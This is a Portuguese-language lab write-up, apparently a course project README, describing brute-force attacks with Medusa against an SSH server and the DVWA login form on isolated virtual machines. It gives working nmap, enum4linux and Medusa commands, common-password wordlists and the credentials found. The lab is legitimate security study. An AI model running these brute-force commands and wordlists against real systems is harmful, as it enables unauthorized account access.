# Desafio de Projeto – Ataques de Força Bruta (Bruteforce) com Medusa

Laboratório prático de **teste de intrusão (pentest)** em ambiente controlado, com o objetivo de aplicar técnicas de reconhecimento e ataques de força bruta contra credenciais de autenticação, utilizando **Kali Linux** como máquina atacante e dois alvos vulneráveis isolados em rede host-only (VirtualBox).

> ⚠️ **Aviso:** todo o laboratório foi executado em **máquinas virtuais isoladas, de propriedade do autor**, em rede privada (`192.168.56.0/24`), exclusivamente para fins de estudo. Técnicas de força bruta e enumeração só devem ser aplicadas em ambientes próprios ou com autorização explícita.

## Objetivo

Simular as etapas iniciais de um teste de intrusão — reconhecimento, enumeração de serviços e ataque de força bruta — contra dois serviços distintos:

- **Serviço SSH** (porta 22) em um host Linux;
- **Aplicação Web DVWA** (Damn Vulnerable Web Application), através do formulário de login HTTP.

## Ambiente de teste

| Papel | Endereço IP | Observações |
|---|---|---|
| Atacante | Kali Linux | Máquina com as ferramentas de pentest |
| Alvo 1 – SSH | `192.168.56.101` | Linux Ubuntu, OpenSSH 10.2p1 |
| Alvo 2 – Web | `192.168.56.102` | Aplicação DVWA (`/dvwa/login.php`) |

## Ambiente virtualizado (VirtualBox)

Todo o laboratório foi montado no **Oracle VirtualBox**, com as três máquinas virtuais conectadas na mesma rede **Host-Only** (`192.168.56.0/24`), garantindo isolamento total do ambiente em relação à rede externa:

- **Kali Linux** (atacante) — VM pronta (imagem oficial do Kali para VirtualBox), apenas importada e adicionada à rede Host-Only.
- **Metasploitable2** (alvo 2 – Web/DVWA, `192.168.56.102`) — também utilizada a VM pronta oficial (já vem com o DVWA e demais serviços vulneráveis pré-instalados), apenas importada e adicionada à rede Host-Only.
- **Ubuntu** (alvo 1 – SSH, `192.168.56.101`) — instalação própria, configurada manualmente no VirtualBox:

| Configuração | Valor |
|---|---|
| Nome da VM | `ubt` |
| Sistema Operacional | Ubuntu (64-bit) |
| Memória base | 2372 MB |
| Ordem de boot | Disquete, Óptico, Disco Rígido, Rede |
| Aceleração | Paginação aninhada (Nested Paging), Paravirtualização |
| Memória de vídeo | 16 MB |
| Controlador gráfico | VMSVGA |
| Área de trabalho remota | Desabilitada |
| Armazenamento | Controlador IDE (unidade óptica vazia) + Controlador SATA — `ubt.vdi` (Normal, 20,00 GB) |
| Áudio | Desabilitado |
| Rede — Adaptador 1 | Intel PRO/1000 MT Desktop, modo **Host-Only Adapter** ('VirtualBox Host-Only Ethernet Adapter') |
| Controlador USB | OHCI, EHCI (sem filtros de dispositivo ativos) |
| Pastas compartilhadas | Nenhuma |

![Configuração da VM Ubuntu no VirtualBox](images/00-vm-ubuntu-configuracao-virtualbox.png)

## Ferramentas utilizadas

- **ping** – teste de conectividade
- **nmap** – varredura e identificação de serviços/versões
- **enum4linux** – enumeração de serviços e informações do alvo web
- **Medusa** – ferramenta de força bruta (módulos `ssh` e `http`)
- **DevTools do navegador** – identificação da requisição/resposta HTTP de login do DVWA
- Geração de wordlists com apoio de IA (Gemini), via `echo -e`

## Metodologia

### 1. Verificação de conectividade

Antes de qualquer enumeração, foi validada a conectividade entre o atacante e o alvo com `ping`:

```bash
ping 192.168.56.101 -c 4
```

4 pacotes enviados, 0% de perda — alvo acessível.

![Teste de conectividade](images/images/img-01-connective.png)

### 2. Enumeração de serviços

**Alvo SSH (`.101`)** — varredura de portas e detecção de versão de serviço com Nmap:

```bash
nmap -sV 192.168.56.101
```

Resultado: porta `22/tcp` aberta, serviço `OpenSSH 10.2p1 (Ubuntu Linux)`.

![Enumeração de portas com Nmap](images/img-02-port-end-service-open.png)

**Alvo Web (`.102`)** — enumeração de serviços e informações com enum4linux, salvando a saída em arquivo:

```bash
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

![Enumeração com enum4linux](images/listing-services-and-information.png)

Com os serviços abertos identificados, foi possível direcionar o ataque de força bruta.

### 3. Criação das wordlists

As listas de usuários e senhas foram criadas com o apoio de uma IA (Gemini), a partir do seguinte prompt:

> "Gere um único comando `echo -e` para criar os arquivos `users.txt` e `pass.txt` contendo os usuários e senhas mais comuns em ambientes Linux/Ubuntu, baseado nas wordlists públicas mais usadas."

O resultado gerado foi posteriormente reduzido ("enxugado"), para diminuir o volume de tentativas e facilitar a análise do resultado:

```bash
echo -e "root\nubuntu\nadmin\nuser\ntest\ndev\nguest\npostgres\nmysql\nsupport\noperator\nbackup\nftp\nwww-data" > users_project.txt && \
echo -e "123456\npassword\n12345678\nqwerty\n123456789\n12345\nadmin\nroot\nubuntu\npassw0rd\nletmein\nwelcome\n123123\nabc123" > pass_project.txt
```

![Criação das wordlists para SSH](images/img-03-create-wordlist.png)

Arquivos correspondentes disponíveis em [`wordlists/users_project.txt`](wordlists/users_project.txt) e [`wordlists/pass_project.txt`](wordlists/pass_project.txt).

Para o ataque de password spray contra os serviços do alvo web, também foram criadas listas específicas de usuário/senha:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt && \
echo -e "password\n123456\npassword\nWelcome123\nmsfadmin" > pass_spray.txt
```

![Criação de wordlist de spray](images/img-WEB-create-wordlist.png)

Arquivos em [`wordlists/smb_users.txt`](wordlists/smb_users.txt) e [`wordlists/pass_spray.txt`](wordlists/pass_spray.txt).

### 4. Ataque de força bruta via SSH (Medusa)

Com o host, as wordlists, o protocolo de conexão (`ssh`) e o número de threads simultâneas (`-t 2`) definidos, o ataque foi executado com:

```bash
medusa -h 192.168.56.101 -U users_project.txt -P pass_project.txt -M ssh -t 2
```

![Comando Medusa contra SSH](images/img-04-command-medusa.png)

**Resultado:** o Medusa testou as combinações de usuário/senha e encontrou uma credencial válida:

```
ACCOUNT FOUND: [ssh] Host: 192.168.56.101 User: guest Password: 123456 [SUCCESS]
```

Durante a execução, o serviço também apresentou instabilidade com o número de threads configurado (mensagens `NOTICE: Login thread prematurely ended`), o que fez o Medusa reduzir automaticamente a quantidade de conexões simultâneas e reenfileirar algumas credenciais para nova tentativa.

![Resultado do ataque SSH](images/Results.png)

### 5. Ataque de força bruta via Web (DVWA)

Para o alvo web, o primeiro passo foi identificar, pelas ferramentas de desenvolvedor do navegador, a estrutura da requisição de login do DVWA (`POST /dvwa/login.php`), observando os campos do formulário enviados (`username`, `password`, `Login`):

![Identificando a requisição de login](images/img-Web-identifying-request.png)

Em seguida, foi identificada a resposta exibida pela aplicação em caso de falha de autenticação — a mensagem **"Login failed"** — usada como critério (`FAIL`) para o Medusa reconhecer tentativas malsucedidas:

![Identificando a resposta de falha](images/img-Web-identifying-response.png)

Com a requisição e a condição de falha mapeadas, o comando do Medusa foi montado utilizando o módulo `http`:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

![Comando Medusa contra o DVWA](images/img-Web-applying-concepts-and-captured-information-to-perform-a-barute-force-attack..png)

**Resultado:** o Medusa reportou diversas combinações de usuário/senha como válidas, entre elas `msfadmin:password`, `admin:123456`, `root:123456`, `msfadmin:123456`, `user:qwerty`, `user:msfadmin`, `user:password` e `user:123456`.

![Resultado do ataque ao DVWA](images/Results-web.png)

## Observações e aprendizados

- O log do ataque web exibiu avisos (`WARNING: Invalid method: PAGE/FORM/FAIL=Login failed`) antes das tentativas efetivas, indicando que a sintaxe multilinha do comando precisa de atenção (uso de `\` ao final de cada linha) para que os parâmetros `-m` sejam interpretados corretamente pelo Medusa.
- Praticamente todas as combinações testadas contra o DVWA foram reportadas como `[SUCCESS]`. Isso é um indício de **falso positivo**: aplicações como o DVWA costumam depender de cookie de sessão/token para validar o login, e a string de `FAIL` configurada pode não cobrir todos os cenários de erro retornados pelo servidor. Antes de considerar uma credencial como confirmada, é importante validar manualmente o login (como feito na etapa de identificação da resposta de falha).
- Já o ataque contra o SSH foi mais conservador: apenas uma credencial (`guest:123456`) foi efetivamente confirmada, e o próprio Medusa ajustou o número de threads ao perceber instabilidade na conexão — comportamento esperado e mais confiável para esse tipo de serviço.
- Reduzir o tamanho das wordlists (depois de geradas por IA) ajudou a tornar o teste mais rápido e o resultado mais fácil de analisar.

## Tecnologias / Ferramentas

`Kali Linux` · `Nmap` · `enum4linux` · `Medusa` · `DVWA` · `Bash`
